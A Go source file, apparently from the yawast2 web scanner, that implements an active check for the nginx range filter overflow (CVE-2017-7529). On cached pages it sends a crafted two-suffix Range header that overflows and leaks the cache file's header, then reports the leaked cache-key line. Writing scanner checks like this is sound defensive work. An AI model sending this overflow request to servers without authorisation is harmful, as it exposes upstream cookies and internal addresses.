package apps

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(NginxRange{}) }

const ruleNginxRange = "app.nginx.cve-2017-7529"

// nginxCacheKey is the cache key line in an nginx cache file's header.
var nginxCacheKey = regexp.MustCompile(`\nKEY: [^\r\n]{1,300}`)

// nginxCacheHeaders name a cache's answer; nginx sets none of its own, but
// configurations add one ($upstream_cache_status).
var nginxCacheHeaders = []string{"X-Proxy-Cache", "X-Cache", "X-Cache-Status", "X-Nginx-Cache", "X-Cache-Nginx"}

// NginxRange checks nginx for CVE-2017-7529 (0.5.6 to 1.13.2, and 1.12.0):
// the range filter's integer overflow lets a request with two suffix
// ranges whose sum wraps read before the response body. On a response
// served from nginx's cache, that is the cache file's header: the cache
// key and the upstream's response headers (cookies, internal addresses).
//
// Only on pages whose headers show a cache hit (X-Cache and the like:
// elsewhere the same ranges would read nginx's memory), and where the
// version doesn't rule it out: it asks for the page's length plus 605
// bytes from its end, and a second range making the sum wrap. A cache
// key line (KEY: ...) in the answer is the finding; only that line is
// kept. Validated on 1.13.2 and 1.13.3 in test/labs/nginx-range.
type NginxRange struct{}

func (NginxRange) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.nginx-range",
		Name: "nginx range filter overflow (CVE-2017-7529)",
		Description: "On a page nginx serves from its cache, requests two suffix ranges whose sum overflows: the cache " +
			"file's key in the answer means the cache file's header (the upstream's response headers) can be read.",
		Phase:         engine.PhaseActive,
		Affects:       []engine.Affected{{Product: "nginx", Versions: []string{"0.5.6 - 1.12.0", "1.13.0 - 1.13.2"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "nginx", "disclosure"},
		Rules:         []string{ruleNginxRange},
	}
}

func cacheHit(h http.Header) bool {
	for _, k := range nginxCacheHeaders {
		if strings.Contains(strings.ToUpper(h.Get(k)), "HIT") {
			return true
		}
	}
	return false
}

func (NginxRange) Run(ctx context.Context, env *engine.Env) error {
	tried := 0
	for _, ex := range pages(env) {
		if tried >= 3 || ctx.Err() != nil {
			break
		}
		if ex.Response.StatusCode != http.StatusOK || !sameOrigin(env.Target, ex.Request.URL) {
			continue
		}
		page := ex.Request.URL.String()
		// The page again: a hit now, and its length as cached.
		again, err := env.HTTP.Get(ctx, page)
		if err != nil || !cacheHit(again.Response.Header) || len(again.Body) == 0 {
			continue
		}
		tried++
		n := int64(len(again.Body)) + 605
		// The second suffix makes the two sum past 2^63: nginx's check
		// overflows and the start goes negative.
		rng := fmt.Sprintf("bytes=-%d,-%d", n, uint64(1<<63)-uint64(n))
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, page, nil)
		if err != nil {
			return nil
		}
		req.Header.Set("Range", rng)
		rx, err := env.HTTP.Do(req)
		if err != nil {
			continue
		}
		key := nginxCacheKey.Find(rx.Body)
		if key == nil {
			continue
		}
		line := string(bytes.TrimSpace(key))
		ev := rx.Evidence()
		if ev.Response != nil {
			ev.Response.Body = "" // the cache file's header: kept out of the report
		}
		ev.Payload = "Range: " + rng
		ev.Highlight = line
		ev.Data = map[string]string{"shown": "the answer held the cache file's key (" + line +
			"): the bytes before the body, the cache file's header with the upstream's response headers, were read"}
		env.Emit(finding.Finding{RuleID: ruleNginxRange, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: page, Method: http.MethodGet, Parameter: "Range", ParameterIn: "header"},
			Evidence: ev})
		return nil
	}
	return nil
}
